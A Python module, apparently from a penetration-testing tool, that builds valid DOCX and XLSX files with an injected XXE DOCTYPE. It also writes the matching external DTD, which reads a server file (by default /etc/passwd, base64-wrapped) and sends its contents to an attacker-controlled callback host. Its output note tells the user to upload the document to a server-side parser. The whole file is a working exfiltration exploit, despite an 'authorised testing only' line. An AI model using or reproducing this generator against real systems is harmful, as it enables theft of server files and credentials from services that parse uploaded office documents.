"""Office Open XML (DOCX / XLSX) XXE generator.

OOXML files are ZIP archives of XML parts. Some server-side processors parse
those parts with an XXE-vulnerable XML reader. This module builds a minimal
*valid* document and injects an external-entity DOCTYPE into a chosen part so
the parser fetches our DTD on open — driving the same OOB file-read/exfil as
the file-read vector.

The DTD URL is query-string-free (http://host/<probe>.dtd); the caller
registers the matching DTD in the ProbeRegistry so the catcher serves it.

For authorised testing only.
"""
import io
import zipfile

from . import payloads

CT = "http://schemas.openxmlformats.org/package/2006/content-types"
REL = "http://schemas.openxmlformats.org/package/2006/relationships"
OFFICE_REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"

XMLDECL = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'


def _doctype(root_local, host, probe_id):
    return (
        f'<!DOCTYPE {root_local} [\n'
        f'  <!ENTITY % xxe SYSTEM "http://{host}/{probe_id}.dtd">\n'
        '  %xxe;\n'
        ']>'
    )


def _inject(xml, doctype_block):
    """Insert the DOCTYPE right after the XML declaration."""
    marker = "?>"
    i = xml.find(marker)
    if i != -1:
        return xml[: i + len(marker)] + "\n" + doctype_block + xml[i + len(marker):]
    return doctype_block + "\n" + xml


# ── minimal valid skeletons ────────────────────────────────────

def _docx_parts():
    return {
        "[Content_Types].xml":
            f'{XMLDECL}\n<Types xmlns="{CT}">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
            '</Types>',
        "_rels/.rels":
            f'{XMLDECL}\n<Relationships xmlns="{REL}">'
            f'<Relationship Id="rId1" Type="{OFFICE_REL}/officeDocument" Target="word/document.xml"/>'
            '</Relationships>',
        "word/document.xml":
            f'{XMLDECL}\n<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            '<w:body><w:p><w:r><w:t>report</w:t></w:r></w:p></w:body></w:document>',
    }


def _xlsx_parts():
    SS = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    return {
        "[Content_Types].xml":
            f'{XMLDECL}\n<Types xmlns="{CT}">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
            '</Types>',
        "_rels/.rels":
            f'{XMLDECL}\n<Relationships xmlns="{REL}">'
            f'<Relationship Id="rId1" Type="{OFFICE_REL}/officeDocument" Target="xl/workbook.xml"/>'
            '</Relationships>',
        "xl/workbook.xml":
            f'{XMLDECL}\n<workbook xmlns="{SS}" xmlns:r="{OFFICE_REL}">'
            '<sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>',
        "xl/_rels/workbook.xml.rels":
            f'{XMLDECL}\n<Relationships xmlns="{REL}">'
            f'<Relationship Id="rId1" Type="{OFFICE_REL}/worksheet" Target="worksheets/sheet1.xml"/>'
            '</Relationships>',
        "xl/worksheets/sheet1.xml":
            f'{XMLDECL}\n<worksheet xmlns="{SS}"><sheetData>'
            '<row r="1"><c r="A1" t="inlineStr"><is><t>report</t></is></c></row>'
            '</sheetData></worksheet>',
    }


# which part to poison, and its root element local name
DOCX_PARTS = {
    "word/document.xml": "w:document",
    "[Content_Types].xml": "Types",
}
XLSX_PARTS = {
    "xl/workbook.xml": "workbook",
    "xl/worksheets/sheet1.xml": "worksheet",
    "[Content_Types].xml": "Types",
}


def generate_office(fmt, host, probe_id, target_file="/etc/passwd",
                    wrapper="php-base64", part=None):
    """Build a poisoned office doc.

    Returns: (filename, bytes, embedded_xml, dtd, note)
    """
    fmt = fmt.lower()
    if fmt == "docx":
        parts = _docx_parts()
        choices = DOCX_PARTS
        default_part = "word/document.xml"
        ext = "docx"
    elif fmt == "xlsx":
        parts = _xlsx_parts()
        choices = XLSX_PARTS
        default_part = "xl/workbook.xml"
        ext = "xlsx"
    else:
        raise ValueError(f"unknown office format: {fmt}")

    target_part = part if part in choices else default_part
    root_local = choices[target_part]

    # inject DOCTYPE into the chosen part
    doctype = _doctype(root_local, host, probe_id)
    parts[target_part] = _inject(parts[target_part], doctype)
    embedded = parts[target_part]

    # the DTD the catcher must serve for this probe (file-read style)
    res = payloads.wrap_resource(target_file, wrapper)
    dtd = (
        f'<!ENTITY % file SYSTEM "{res}">\n'
        '<!ENTITY % wrap "<!ENTITY exfil SYSTEM '
        f"'http://{host}/{probe_id}?c=%file;'>\">\n"
        '%wrap;'
    )

    # zip it
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, content in parts.items():
            z.writestr(name, content)
    data = buf.getvalue()

    note = (
        f"Poisoned {ext.upper()} ({len(data)} bytes), XXE in '{target_part}'. "
        f"Upload to a server-side {ext} parser. Exfiltrates {target_file} "
        f"via {wrapper} (decode the base64 in the 'c=' callback)."
    )
    filename = f"{probe_id}.{ext}"
    return filename, data, embedded, dtd, note
